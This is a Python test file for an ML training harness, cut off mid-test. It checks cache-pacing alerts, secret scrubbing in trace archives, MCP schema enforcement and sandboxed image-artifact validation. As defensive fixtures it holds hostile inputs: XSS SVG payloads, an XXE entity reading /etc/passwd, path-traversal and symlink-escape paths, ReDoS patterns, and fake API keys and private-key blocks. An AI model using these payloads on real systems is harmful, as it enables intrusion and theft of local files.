#!/usr/bin/env python3
"""Tier 12 verification tests (v5.0.0 Features #2, #5, #9):
- Feature #2: Prompt-Cache-TTL Physics (`nnharness.cache_pacing`) + `CACHE_TTL_EXCEEDED` /
  `CACHE_COMPACTION_RISK` alerts (`nnharness.alerts`) + <=15-line staged `HANDOFF.md`
- Feature #5: Zero-Leakage Trace Archive (`nnharness.traces`) + 9th strictly read-only MCP tool
  `nn_search_traces` & strict `additionalProperties: false` / `enum` schemas (`nnharness.mcp_server`)
- Feature #9: Sandboxed Visual Acceptance artifacts (`nnharness.score`) + read-only
  `GET /api/artifact/<run_id>/<filename>` (CSP sandbox, allowlist, SHA-256 verify, traversal block)
  + Before vs. After visual compare panel & static offline base64 export (`nnharness.webui`)

Pure stdlib only (Python 3.8+). Run directly: python tests/test_tier12_v5_cache_traces_ui.py
"""
from __future__ import annotations

import base64
import hashlib
import io
import json
import os
import re
import struct
import sys
import threading
import time
import urllib.error
import urllib.request
import zlib
from pathlib import Path
from typing import Dict, Tuple

sys.path.insert(0, str(Path(__file__).resolve().parent))
import kitlib  # noqa: E402

from nnharness import _common as mod_common  # noqa: E402
from nnharness import _scrub as mod_scrub  # noqa: E402
from nnharness import alerts as mod_alerts  # noqa: E402
from nnharness import cache_pacing as mod_cache  # noqa: E402
from nnharness import mcp_server as mod_mcp  # noqa: E402
from nnharness import score as mod_score  # noqa: E402
from nnharness import traces as mod_traces  # noqa: E402
from nnharness import webui as mod_webui  # noqa: E402


def _make_minimal_png(rgb: Tuple[int, int, int] = (56, 189, 248)) -> bytes:
    """Create a valid 1x1 RGB PNG byte stream using pure Python stdlib."""
    sig = b"\x89PNG\r\n\x1a\n"

    def _chunk(ctype: bytes, data: bytes) -> bytes:
        crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)

    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
    raw_scanline = b"\x00" + bytes(rgb)
    idat = zlib.compress(raw_scanline)
    return sig + _chunk(b"IHDR", ihdr) + _chunk(b"IDAT", idat) + _chunk(b"IEND", b"")


def _make_minimal_jpeg() -> bytes:
    return b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xd9"


def _make_minimal_webp() -> bytes:
    body = b"VP8 \x04\x00\x00\x00\x00\x00\x00\x00"
    return b"RIFF" + struct.pack("<I", 4 + len(body)) + b"WEBP" + body


def _snapshot_tree(root: Path) -> Dict[str, Tuple[int, str]]:
    snap: Dict[str, Tuple[int, str]] = {}
    for p in sorted(root.rglob("*")):
        if ".git" in p.parts:
            continue
        if p.is_file():
            rel = p.relative_to(root).as_posix()
            data = p.read_bytes()
            snap[rel] = (len(data), hashlib.sha256(data).hexdigest())
    return snap


def _http_get_raw(
    url: str,
    timeout: float = 10.0,
    headers: Dict[str, str] = None,
) -> Tuple[int, Dict[str, str], bytes]:
    req = urllib.request.Request(url, method="GET", headers=dict(headers or {}))
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            return resp.status, hdrs, resp.read()
    except urllib.error.HTTPError as e:
        hdrs = {k.lower(): v for k, v in (e.headers.items() if e.headers else [])}
        return e.code, hdrs, e.read()


def _http_post_raw(
    url: str,
    body: bytes = b"{}",
    timeout: float = 10.0,
) -> Tuple[int, bytes]:
    req = urllib.request.Request(
        url,
        data=body,
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


# ------------------------------------------------------------------ 1. Cache Pacing & Staged Handoff

def test_cache_pacing_and_alerts(s: kitlib.Suite) -> None:
    print("== 1. Prompt-Cache-TTL Physics, Staged Handoff & Alerts ==")
    # 1a. Provider profiles check (Gemini 4 Neon 20x discount / 95% savings)
    neon = mod_cache.PROVIDER_CACHE_PROFILES.get("gemini-4-neon")
    s.check(
        isinstance(neon, dict)
        and neon["ttl_s"] == 300.0
        and abs(neon["discount"] - 0.95) < 1e-9
        and abs((neon["base_usd_per_mtok"] / neon["cached_usd_per_mtok"]) - 20.0) < 1e-6
        and "claude" in mod_cache.PROVIDER_CACHE_PROFILES
        and "codex" in mod_cache.PROVIDER_CACHE_PROFILES,
        "PROVIDER_CACHE_PROFILES defines gemini-4-neon (300s TTL, 95% / 20x discount), claude, codex",
        "t12.cache.profiles",
    )

    # 1b. Warm hit vs >300s cold TTL cliff + rotation counter + dict round-trip
    tracker = mod_cache.CachePacingTracker(provider="gemini-4-neon", ttl_s=280.0, rotate_every=3)
    t1 = tracker.record_turn(
        elapsed_since_prev_s=45.0,
        input_tokens=100_000,
        cached_tokens=95_000,
        output_tokens=1_000,
        eval_s=35.0,
        iteration=1,
    )
    t2 = tracker.record_turn(
        elapsed_since_prev_s=315.0,
        input_tokens=100_000,
        cached_tokens=0,
        output_tokens=1_000,
        eval_s=290.0,
        iteration=2,
    )
    t3 = tracker.record_turn(
        elapsed_since_prev_s=60.0,
        input_tokens=100_000,
        cached_tokens=90_000,
        output_tokens=500,
        eval_s=40.0,
        iteration=3,
    )
    summ = tracker.summary()
    s.check(
        t1["ttl_exceeded"] is False
        and abs(t1["cache_hit_ratio"] - 0.95) < 1e-4
        and t1["saved_usd"] > 0.25
        and t1["cache_miss_penalty_usd"] == 0.0
        and t2["ttl_exceeded"] is True
        and t2["cache_miss_penalty_usd"] > 0.20
        and t3["should_rotate"] is True
        and summ["ttl_breaches"] == 1
        and summ["should_rotate"] is True
        and summ["compaction_risk"] is True
        and summ["recommended_max_eval_s"] == 260.0,
        f"Warm hit vs 315s TTL cliff tracked accurately (saved=${summ['total_saved_usd']:.4f}, penalty=${summ['total_miss_penalty_usd']:.4f})",
        "t12.cache.tracker_physics",
    )

    # Round-trip to_dict / from_dict and mark_rotated
    serialized = tracker.to_dict()
    reloaded = mod_cache.CachePacingTracker.from_dict(serialized)
    s.check(
        reloaded.summary() == summ,
        "CachePacingTracker.to_dict()/from_dict() round-trip preserves exact summary metrics",
        "t12.cache.roundtrip",
    )
    reloaded.mark_rotated()
    s.check(
        reloaded.session_turns == 0 and reloaded.rotations == 1 and reloaded.summary()["should_rotate"] is False,
        "mark_rotated() resets session_turns and clears should_rotate",
        "t12.cache.rotate",
    )

    # 1c. Staged HANDOFF.md strictly <= 15 lines even with large inputs + alert wiring
    with kitlib.temp_project(prefix="nn-t12-cache-") as proj:
        cdir = proj / "experiments" / "loop" / "camp-cache"
        cdir.mkdir(parents=True, exist_ok=True)
        handoff_path = cdir / "HANDOFF.md"
        mod_cache.write_staged_handoff(
            handoff_path,
            campaign="camp-cache",
            round_num=4,
            best_commit="abcdef1234567890",
            best_score=0.9142,
            kept_summaries=[f"kept improvement #{i} with cosine schedule" for i in range(25)],
            dead_ends=[f"dead end #{i} exploded grad norm" for i in range(20)],
            next_hypotheses=[f"try hypothesis #{i} with weight decay" for i in range(20)],
            max_lines=15,
        )
        lines = handoff_path.read_text(encoding="utf-8").splitlines()
        body = "\n".join(lines)
        tmp_leftovers = list(cdir.glob("*.tmp"))
        s.check(
            len(lines) <= 15
            and len(lines) >= 5
            and "[STATE]" in body
            and "[KEPT]" in body
            and "[DEAD_END]" in body
            and "[NEXT]" in body
            and "abcdef123456" in body
            and len(tmp_leftovers) == 0,
            f"write_staged_handoff wrote {len(lines)} lines (<=15) with STATE/KEPT/DEAD_END/NEXT and zero .tmp leftovers",
            "t12.cache.handoff_15lines",
        )

        # Write cache-pacing.json and confirm alerts.scan_alerts fires both CACHE_TTL_EXCEEDED & CACHE_COMPACTION_RISK
        (cdir / "cache-pacing.json").write_text(json.dumps(serialized, indent=2), encoding="utf-8")
        al_res = mod_alerts.scan_alerts(proj)
        by_code = {a["code"]: a for a in al_res["alerts"]}
        cp_agg = al_res.get("cache_pacing") or {}
        s.check(
            "CACHE_TTL_EXCEEDED" in by_code
            and by_code["CACHE_TTL_EXCEEDED"]["severity"] == "warning"
            and "CACHE_COMPACTION_RISK" in by_code
            and by_code["CACHE_COMPACTION_RISK"]["severity"] == "warning"
            and cp_agg.get("ttl_breaches") == 1
            and cp_agg.get("total_turns") == 3
            and cp_agg.get("total_saved_usd", 0.0) > 0.0,
            "alerts.scan_alerts emits CACHE_TTL_EXCEEDED + CACHE_COMPACTION_RISK warnings and returns cache_pacing telemetry",
            "t12.cache.alerts",
        )


# ------------------------------------------------------------------ 2. Zero-Leakage Trace Archive & 9th MCP Tool

def test_traces_and_mcp_v5(s: kitlib.Suite) -> None:
    print("== 2. Zero-Leakage Trace Archive & 9th Strict-Schema MCP Tool ==")
    with kitlib.temp_project(prefix="nn-t12-traces-") as proj:
        cfg_p = proj / ".claude" / "nn-training.json"
        cfg = json.loads(cfg_p.read_text(encoding="utf-8"))
        cfg["sealed_paths"] = ["data/test/**", "eval/**"]
        cfg["sealed_tokens"] = ["CANARY_SECRET_V5_TOKEN"]
        cfg_p.write_text(json.dumps(cfg, indent=2), encoding="utf-8")

        dirty_diff = "\n".join([
            "diff --git a/train.py b/train.py",
            "--- a/train.py",
            "+++ b/train.py",
            "@@ -1,3 +1,4 @@",
            "-LR = 1e-3",
            "+LR = 3e-4  # cosine warmup",
            "+# leaked token CANARY_SECRET_V5_TOKEN",
            "diff --git a/.env b/.env",
            "--- a/.env",
            "+++ b/.env",
            "@@ -1 +1 @@",
            "+OPENAI_API_KEY=sk-supersecret1234567890",
            'diff --git "a/data/test/caf\\303\\251.csv" "b/data/test/caf\\303\\251.csv"',
            '--- "a/data/test/caf\\303\\251.csv"',
            '+++ "b/data/test/caf\\303\\251.csv"',
            "@@ -1 +1 @@",
            "+SEALED_CAFE_ROW_999",
            "diff --git a/keys/id_ed25519 b/keys/id_ed25519",
            "--- a/keys/id_ed25519",
            "+++ b/keys/id_ed25519",
            "@@ -1,3 +1,3 @@",
            "+-----BEGIN OPENSSH PRIVATE KEY-----",
            "+b3BlbnNzaC1rZXktdjEAAAAACm5vbmU=",
            "+-----END OPENSSH PRIVATE KEY-----",
        ])

        p1 = mod_traces.record_iteration_trace(
            proj,
            campaign="main-exp",
            iteration=1,
            commit="1111aaaa",
            verdict="keep",
            score=0.881,
            delta=0.042,
            failure_class="clean",
            hypothesis="Add cosine warmup schedule; ignore CANARY_SECRET_V5_TOKEN",
            diff_text=dirty_diff,
            stdout_tail="epoch 10 val_acc=0.881\nAPI_KEY=ghp_supersecret987654321",
            stderr_tail="-----BEGIN OPENSSH PRIVATE KEY-----\nSECRET_KEY_BODY\n-----END OPENSSH PRIVATE KEY-----",
            profiler={"step_ms": 14.2, "note": "CANARY_SECRET_V5_TOKEN"},
            cfg=cfg,
        )
        p2 = mod_traces.record_iteration_trace(
            proj,
            campaign="main-exp",
            iteration=2,
            commit="2222bbbb",
            verdict="crash",
            score=None,
            delta=None,
            failure_class="oom",
            hypothesis="Double batch size to 256 with layer norm",
            diff_text="diff --git a/train.py b/train.py\n+BATCH = 256\n",
            stdout_tail="step 1 starting...",
            stderr_tail="RuntimeError: CUDA out of memory. Tried to allocate 4.00 GiB",
            cfg=cfg,
        )
        raw1 = p1.read_text(encoding="utf-8")
        obj1 = json.loads(raw1)
        s.check(
            p1.name == "iter_0001.json"
            and p2.name == "iter_0002.json"
            and obj1["sealed_scrubbed"] is True
            and obj1["redacted_files_count"] == 3
            and "cosine warmup" in obj1["diff"]
            and "CANARY_SECRET_V5_TOKEN" not in raw1
            and "sk-supersecret1234567890" not in raw1
            and "ghp_supersecret987654321" not in raw1
            and "SEALED_CAFE_ROW_999" not in raw1
            and "b3BlbnNzaC1rZXktdjEAAAAACm5vbmU=" not in raw1
            and "SECRET_KEY_BODY" not in raw1
            and "[REDACTED_SEALED_TOKEN]" in raw1
            and "[REDACTED_PRIVATE_KEY]" in raw1,
            "record_iteration_trace scrubs sealed_paths (incl. non-ASCII), .env, OpenSSH key blocks, API keys, and sealed_tokens",
            "t12.traces.write_scrub",
        )

        # Traversal campaign name must fail closed
        trav_blocked = False
        try:
            mod_traces.record_iteration_trace(
                proj,
                campaign="../escape",
                iteration=1,
                commit="deadbeef",
                verdict="keep",
                cfg=cfg,
            )
        except ValueError:
            trav_blocked = True
        s.check(trav_blocked, "record_iteration_trace rejects path-traversal campaign names", "t12.traces.traversal")

        # Defense-in-depth: hand-plant an un-scrubbed trace JSON and verify search_traces scrubs on read
        planted_path = proj / "experiments" / "traces" / "other-exp" / "iter_0009.json"
        planted_path.parent.mkdir(parents=True, exist_ok=True)
        planted_path.write_text(json.dumps({
            "schema": mod_traces.SCHEMA_TRACE,
            "ts": 1700000000.0,
            "campaign": "other-exp",
            "iteration": 9,
            "commit": "9999ffff",
            "verdict": "discard",
            "failure_class": "nan",
            "hypothesis": "NaN gradient explosion CANARY_SECRET_V5_TOKEN",
            "diff": "diff --git a/.env b/.env\n+SECRET_TOKEN=leaked_at_read_time_42\n",
            "stderr_tail": "loss=nan -----BEGIN PRIVATE KEY-----\nLEAK_PEM_BODY\n-----END PRIVATE KEY-----",
            "stdout_tail": "",
        }), encoding="utf-8")

        # BM25 search, regex search, filters, and read-time scrubbing
        bm25_res = mod_traces.search_traces(proj, query="cosine warmup schedule", cfg=cfg)
        rx_res = mod_traces.search_traces(proj, query=r"CUDA\s+out\s+of\s+memory", regex=True, failure_class="oom", cfg=cfg)
        read_scrub_res = mod_traces.search_traces(proj, query="gradient explosion", campaign="other-exp", cfg=cfg)
        scrub_blob = json.dumps(read_scrub_res)
        s.check(
            bm25_res["ok"]
            and bm25_res["total_matched"] >= 1
            and bm25_res["matches"][0]["iteration"] == 1
            and rx_res["total_matched"] == 1
            and rx_res["matches"][0]["iteration"] == 2
            and rx_res["matches"][0]["failure_class"] == "oom"
            and read_scrub_res["total_matched"] == 1
            and "CANARY_SECRET_V5_TOKEN" not in scrub_blob
            and "leaked_at_read_time_42" not in scrub_blob
            and "LEAK_PEM_BODY" not in scrub_blob,
            "search_traces ranks BM25 + regex + filters and re-scrubs planted un-scrubbed traces on read",
            "t12.traces.search_and_rescrub",
        )

        # 2b. MCP server: 9 tools, strict additionalProperties: false, stdio round-trip, zero disk writes
        tree_before = _snapshot_tree(proj)
        reqs = [
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
            {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"query": "cosine warmup", "campaign": "main-exp", "verdict": "keep", "limit": 5},
            }},
            {"jsonrpc": "2.0", "id": 3, "method": "resources/read", "params": {"uri": "nn://traces"}},
            # Schema rejections (-32602): extra param, bad enum, out-of-range int, wrong type, bad regex
            {"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"query": "cosine", "unknown_extra_field": 123},
            }},
            {"jsonrpc": "2.0", "id": 11, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"verdict": "forged_verdict"},
            }},
            {"jsonrpc": "2.0", "id": 12, "method": "tools/call", "params": {
                "name": "nn_leaderboard",
                "arguments": {"state": "nonexistent_state"},
            }},
            {"jsonrpc": "2.0", "id": 13, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"limit": 999},
            }},
            {"jsonrpc": "2.0", "id": 14, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"regex": "not_a_bool"},
            }},
            {"jsonrpc": "2.0", "id": 15, "method": "tools/call", "params": {
                "name": "nn_search_traces",
                "arguments": {"query": "[unclosed_regex", "regex": True},
            }},
        ]
        in_buf = io.BytesIO(("\n".join(json.dumps(r) for r in reqs) + "\n").encode("utf-8"))
        out_buf = io.BytesIO()
        mod_mcp.serve_stdio(proj, stdin=in_buf, stdout=out_buf)
        resps = {r["id"]: r for r in (json.loads(ln) for ln in out_buf.getvalue().decode("utf-8").splitlines() if ln.strip())}

        tools = resps[1]["result"]["tools"]
        tool_names = [t["name"] for t in tools]
        all_strict = all(
            isinstance(t.get("inputSchema"), dict)
            and t["inputSchema"].get("additionalProperties") is False
            and t["annotations"]["readOnlyHint"] is True
            and t["annotations"]["destructiveHint"] is False
            for t in tools
        )
        search_out = resps[2]["result"]["structuredContent"]
        search_blob = json.dumps(search_out)
        s.check(
            len(tools) == 21
            and "nn_search_traces" in tool_names
            and "nn_audit_stack" in tool_names
            and "nn_mfu_report" in tool_names
            and "nn_capsule_status" in tool_names
            and "nn_query_runs" in tool_names
            and "nn_logged_models" in tool_names
            and all_strict
            and search_out["total_matched"] == 1
            and search_out["matches"][0]["iteration"] == 1
            and "CANARY_SECRET_V5_TOKEN" not in search_blob
            and resps[3]["result"]["contents"][0]["uri"] == "nn://traces",
            "MCP server exposes 21 strictly read-only tools (all additionalProperties:false) + working nn_search_traces & nn://traces",
            "t12.mcp.9tools_strict_schema",
        )
        s.check(
            all(resps[i]["error"]["code"] == -32602 for i in (10, 11, 12, 13, 14, 15)),
            "MCP server enforces strict runtime schema checks (extra keys, invalid enums, range bounds, types, bad regex -> -32602)",
            "t12.mcp.schema_rejections",
        )
        s.check(
            _snapshot_tree(proj) == tree_before,
            "MCP nn_search_traces & schema checks performed zero disk mutations",
            "t12.mcp.zero_writes",
        )

        # 2c. H2 Regression: standalone unified diff (no `diff --git`), bare secrets, env sealed_tokens, literal sealed paths
        cfg_h2 = dict(cfg)
        cfg_h2["sealed_paths"] = ["data/test/**", "data/sealed/**", "eval/**"]
        cfg_h2["sealed_tokens"] = ["CANARY_SECRET_V5_TOKEN", "NN_TEST_V5_SEALED_ENV"]
        cfg_p.write_text(json.dumps(cfg_h2, indent=2), encoding="utf-8")

        os.environ["NN_TEST_V5_SEALED_ENV"] = "ENV_SUPER_SECRET_VALUE_777"
        try:
            standalone_diff = "\n".join([
                "--- a/data/sealed/holdout.json",
                "+++ b/data/sealed/holdout.json",
                "@@ -1 +1 @@",
                "+secret_label_standalone_999",
                "--- a/train.py",
                "+++ b/train.py",
                "@@ -1 +1 @@",
                "+LR = 2e-4  # safe standalone hunk",
            ])
            bare_secrets_out = "\n".join([
                "bare openai sk-proj-baresecret123456 and sk-abcdef0123456789abcd",
                "bare gh ghp_1234567890abcdef gho_1234567890abcdef github_pat_11ABCDEF1234567890",
                "bare aws AKIAIOSFODNN7EXAMPLE and gcp AIzaSyA12345678901234567890abcd",
                "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.supersecret",
                "live env val ENV_SUPER_SECRET_VALUE_777",
                "Opened data/sealed/holdout.json and /tmp/proj/data/test/labels.csv and .env.production",
            ])
            p3 = mod_traces.record_iteration_trace(
                proj,
                campaign="h2-camp",
                iteration=3,
                commit="3333cccc",
                verdict="discard",
                failure_class="runtime_error",
                hypothesis="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa! ReDoS target trace",
                diff_text=standalone_diff,
                stdout_tail=bare_secrets_out,
                stderr_tail="traceback in 'data/sealed/my test.csv' using sk-proj-stderrsecret99",
                cfg=cfg_h2,
            )
            raw3 = p3.read_text(encoding="utf-8")
            obj3 = json.loads(raw3)
            s.check(
                obj3["redacted_files_count"] == 1
                and "safe standalone hunk" in obj3["diff"]
                and "secret_label_standalone_999" not in raw3
                and "sk-proj-baresecret123456" not in raw3
                and "sk-abcdef0123456789abcd" not in raw3
                and "ghp_1234567890abcdef" not in raw3
                and "gho_1234567890abcdef" not in raw3
                and "github_pat_11ABCDEF1234567890" not in raw3
                and "AKIAIOSFODNN7EXAMPLE" not in raw3
                and "AIzaSyA12345678901234567890abcd" not in raw3
                and "eyJhbGciOiJIUzI1NiJ9.supersecret" not in raw3
                and "ENV_SUPER_SECRET_VALUE_777" not in raw3
                and "data/sealed/holdout.json" not in raw3
                and "data/test/labels.csv" not in raw3
                and ".env.production" not in raw3
                and "data/sealed/my test.csv" not in raw3
                and "sk-proj-stderrsecret99" not in raw3
                and "[REDACTED_SECRET]" in raw3
                and "[REDACTED_SEALED_PATH]" in raw3
                and "[REDACTED_SEALED_TOKEN]" in raw3,
                "H2: standalone unified diffs drop sealed hunks; bare secrets, env sealed_tokens, and literal sealed paths scrubbed",
                "t12.traces.h2_standalone_diff_and_secrets",
            )

            # 2d. H2 Regression: ReDoS guard rejects exponential AND bounded polynomial regexes fail-closed in <0.1s
            redos_patterns = [
                "(a+)+b",
                "(a*)*b",
                "(.+)+b",
                "(a|aa)+b",
                "(?:[a-z]+)+$",
                "(a)\\1+",
                ".*.*.*.*!$",
                "a{1,50}b?" * 7 + "a{1,50}c",
                "a{1,50}b?a{1,50}c",
                "a" * 201,
            ]
            t0 = time.monotonic()
            all_blocked_direct = True
            all_blocked_mcp = True
            for pat in redos_patterns:
                try:
                    mod_traces.search_traces(proj, query=pat, regex=True, campaign="h2-camp", cfg=cfg_h2)
                    all_blocked_direct = False
                except ValueError:
                    pass
                mcp_r = mod_mcp.handle_request(proj, {
                    "jsonrpc": "2.0",
                    "id": 99,
                    "method": "tools/call",
                    "params": {"name": "nn_search_traces", "arguments": {"query": pat, "regex": True, "campaign": "h2-camp"}},
                })
                if not ("error" in mcp_r and mcp_r["error"]["code"] == -32602):
                    all_blocked_mcp = False
            redos_elapsed = time.monotonic() - t0
            safe_rx = mod_traces.search_traces(proj, query=r"safe\s+standalone\s+hunk", regex=True, campaign="h2-camp", cfg=cfg_h2)
            # Also verify scrub_fingerprint caching & invalidation when sealed_tokens changes
            cfg_h2_extra = dict(cfg_h2, sealed_tokens=list(cfg_h2["sealed_tokens"]) + ["safe standalone hunk"])
            rescrubbed = mod_traces.search_traces(proj, query="LR", campaign="h2-camp", cfg=cfg_h2_extra)
            s.check(
                all_blocked_direct
                and all_blocked_mcp
                and redos_elapsed < 0.5
                and safe_rx["total_matched"] == 1
                and bool(obj3.get("scrub_fingerprint"))
                and "safe standalone hunk" not in json.dumps(rescrubbed),
                f"H2: ReDoS guard rejected all {len(redos_patterns)} exponential+polynomial regexes (-32602) in {redos_elapsed:.3f}s; fingerprint cache re-scrubs on config change",
                "t12.traces.h2_redos_guard",
            )

            # 2e. Red-team regression: forged on-disk `sealed_scrubbed: true` + matching `scrub_fingerprint` MUST STILL scrub on read,
            # while in-process RAM `_TRACE_DOC_CACHE` keeps repeat queries fast!
            forged_trace = proj / "experiments" / "traces" / "forged-fp" / "iter_0001.json"
            forged_trace.parent.mkdir(parents=True, exist_ok=True)
            forged_trace.write_text(json.dumps({
                "schema": mod_traces.SCHEMA_TRACE,
                "ts": 1700000999.0,
                "campaign": "forged-fp",
                "iteration": 1,
                "commit": "f000baaa",
                "verdict": "keep",
                "failure_class": "clean",
                "sealed_scrubbed": True,
                "scrub_fingerprint": mod_scrub.scrub_config_fingerprint(cfg_h2),
                "hypothesis": "forged fingerprint canary secret sk-proj-ABCDEF1234567890SECRET",
                "diff": "diff --git a/.env b/.env\n+LEAKED_FORGED_ENV=999\n",
                "stdout_tail": "raw key sk-proj-ABCDEF1234567890SECRET",
                "stderr_tail": "",
            }), encoding="utf-8")
            t_cold0 = time.perf_counter()
            forged_res = mod_traces.search_traces(proj, query="forged fingerprint canary", campaign="forged-fp", cfg=cfg_h2)
            _cold_ms = (time.perf_counter() - t_cold0) * 1000.0
            t_warm0 = time.perf_counter()
            forged_res_warm = mod_traces.search_traces(proj, query="forged fingerprint canary", campaign="forged-fp", cfg=cfg_h2)
            warm_ms = (time.perf_counter() - t_warm0) * 1000.0
            forged_blob = json.dumps(forged_res) + json.dumps(forged_res_warm)
            mcp_forged = mod_mcp.handle_request(proj, {
                "jsonrpc": "2.0",
                "id": 100,
                "method": "tools/call",
                "params": {"name": "nn_search_traces", "arguments": {"query": "forged fingerprint canary", "campaign": "forged-fp"}},
            })
            mcp_forged_blob = json.dumps(mcp_forged)
            s.check(
                forged_res["total_matched"] == 1
                and forged_res_warm["total_matched"] == 1
                and "sk-proj-ABCDEF1234567890SECRET" not in forged_blob
                and "sk-proj-ABCDEF1234567890SECRET" not in mcp_forged_blob
                and "LEAKED_FORGED_ENV" not in forged_blob
                and "[REDACTED_SECRET]" in forged_blob
                and warm_ms < 50.0,
                f"Red-team forged on-disk sealed_scrubbed+scrub_fingerprint still scrubbed on read & via MCP (RAM cache repeat={warm_ms:.2f} ms)",
                "t12.traces.forged_fingerprint_rescrub",
            )
        finally:
            os.environ.pop("NN_TEST_V5_SEALED_ENV", None)


# ------------------------------------------------------------------ 3. Visual Artifacts & Sandboxed WebUI

def test_visual_artifacts_and_webui(s: kitlib.Suite) -> None:
    print("== 3. Sandboxed Visual Acceptance Artifacts & Before/After WebUI ==")
    with kitlib.temp_project(prefix="nn-t12-vis-") as proj:
        cfg_p = proj / ".claude" / "nn-training.json"
        cfg = json.loads(cfg_p.read_text(encoding="utf-8"))
        cfg["metric"] = {"name": "val/psnr", "direction": "maximize", "select": "best"}
        cfg["sealed_paths"] = ["data/test/**", "eval/**"]
        cfg_p.write_text(json.dumps(cfg, indent=2), encoding="utf-8")

        # Seed .env + outside PNG for traversal / symlink escape tests
        (proj / ".env").write_text("SECRET_ENV_VALUE=DO_NOT_SERVE\n", encoding="utf-8")
        outside_png = proj / "outside_secret.png"
        outside_png.write_bytes(_make_minimal_png((255, 0, 0)))

        # Seed cache-pacing.json so /api/state also surfaces cache_pacing
        cdir = proj / "experiments" / "loop" / "vis-camp"
        cdir.mkdir(parents=True, exist_ok=True)
        tr = mod_cache.CachePacingTracker(provider="gemini-4-neon", ttl_s=280.0, rotate_every=18)
        tr.record_turn(elapsed_since_prev_s=40.0, input_tokens=80_000, cached_tokens=76_000, output_tokens=500, iteration=1)
        (cdir / "cache-pacing.json").write_text(json.dumps(tr.to_dict(), indent=2), encoding="utf-8")

        # Create two scored runs: r1-before and r2-after
        r1 = proj / "runs" / "r1-before"
        r2 = proj / "runs" / "r2-after"
        r1.mkdir(parents=True, exist_ok=True)
        (r2 / "plots").mkdir(parents=True, exist_ok=True)

        png_before = _make_minimal_png((200, 50, 50))
        png_after = _make_minimal_png((34, 197, 94))
        jpg_bytes = _make_minimal_jpeg()
        webp_bytes = _make_minimal_webp()
        clean_svg = b'<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><rect width="64" height="64" fill="#22c55e"/></svg>'

        (r1 / "before.png").write_bytes(png_before)
        (r1 / "sample.jpg").write_bytes(jpg_bytes)
        (r1 / "sample.webp").write_bytes(webp_bytes)
        (r1 / "unregistered.txt").write_text("SHOULD_NOT_BE_SERVED", encoding="utf-8")

        (r2 / "after.png").write_bytes(png_after)
        (r2 / "plots" / "clean.svg").write_bytes(clean_svg)

        # Malicious / invalid artifacts inside r2 (must be rejected by validate_visual_artifact)
        (r2 / "xss_script.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', encoding="utf-8")
        (r2 / "xss_event.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle r="5"/></svg>', encoding="utf-8")
        (r2 / "xss_jsuri.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><a href="javascript:alert(1)">x</a></svg>', encoding="utf-8")
        (r2 / "xss_foreign.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><div>x</div></foreignObject></svg>', encoding="utf-8")
        (r2 / "xss_xxe.svg").write_text('<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>', encoding="utf-8")
        (r2 / "fake.png").write_text("definitely not a png", encoding="utf-8")
        (r2 / ".env").write_bytes(png_before)  # even with PNG magic bytes, .env* MUST be rejected!

        # Write baseline manifests & score.json
        for rdir, rid, sc_val in ((r1, "r1-before", 28.4), (r2, "r2-after", 31.9)):
            (rdir / "manifest.json").write_text(json.dumps({"run_id": rid, "name": rid, "created_ts": 1700000100.0}), encoding="utf-8")
            (rdir / "heartbeat.json").write_text(json.dumps({"state": "completed", "duration_s": 12.0}), encoding="utf-8")
            (rdir / "score.json").write_text(json.dumps({
                "schema": "expctl.score/v1",
                "ok": True,
                "metric": {"name": "val/psnr", "value": sc_val, "direction": "maximize"},
                "constraints": {"ok": True, "verdicts": []},
            }, indent=2), encoding="utf-8")

        # 3a. register_visual_artifacts accepts valid PNG/JPEG/WebP/SVG and rejects every malicious/invalid file
        reg1 = mod_score.register_visual_artifacts(
            r1, proj, ["before.png", "sample.jpg", "sample.webp", "../outside_secret.png"], cfg=cfg,
        )
        reg2 = mod_score.register_visual_artifacts(
            r2, proj,
            [
                "after.png",
                "plots/clean.svg",
                "xss_script.svg",
                "xss_event.svg",
                "xss_jsuri.svg",
                "xss_foreign.svg",
                "xss_xxe.svg",
                "fake.png",
                ".env",
                str(outside_png),
            ],
            cfg=cfg,
        )
        s.check(
            len(reg1) == 3
            and {a["mime"] for a in reg1} == {"image/png", "image/jpeg", "image/webp"}
            and reg1[0]["sha256"] == hashlib.sha256(png_before).hexdigest()
            and reg1[0]["size_bytes"] == len(png_before)
            and len(reg2) == 2
            and [a["filename"] for a in reg2] == ["after.png", "plots/clean.svg"]
            and reg2[1]["mime"] == "image/svg+xml",
            "register_visual_artifacts accepts PNG/JPEG/WebP/clean SVG with SHA-256 and rejects XSS SVGs, fake magic, .env, traversal, outside paths",
            "t12.visual.register_and_reject",
        )

        # Optional symlink escape check (when OS allows unprivileged symlink creation)
        sym_path = r2 / "sym_escape.png"
        sym_created = False
        try:
            os.symlink(str(outside_png), str(sym_path))
            sym_created = True
        except OSError:
            sym_created = False
        if sym_created:
            _rp, _rec, sym_err = mod_score.validate_visual_artifact(r2, proj, "sym_escape.png", cfg=cfg)
            s.check(
                sym_err is not None and _rp is None,
                f"validate_visual_artifact blocked symlink escape outside run_dir ({sym_err})",
